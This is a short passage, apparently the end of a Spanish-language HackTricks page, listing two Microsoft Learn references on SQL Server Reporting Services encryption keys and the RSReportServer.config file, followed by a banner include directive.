- [14] [Microsoft Learn: almacenar datos cifrados del servidor de informes](https://learn.microsoft.com/en-us/sql/reporting-services/install-windows/ssrs-encryption-keys-store-encrypted-report-server-data?view=sql-server-ver16)
- [15] [Microsoft Learn: archivo de configuración RSReportServer.config](https://learn.microsoft.com/en-us/sql/reporting-services/report-server/rsreportserver-config-configuration-file?view=sql-server-ver17)

{{#include ../../banners/hacktricks-training.md}}
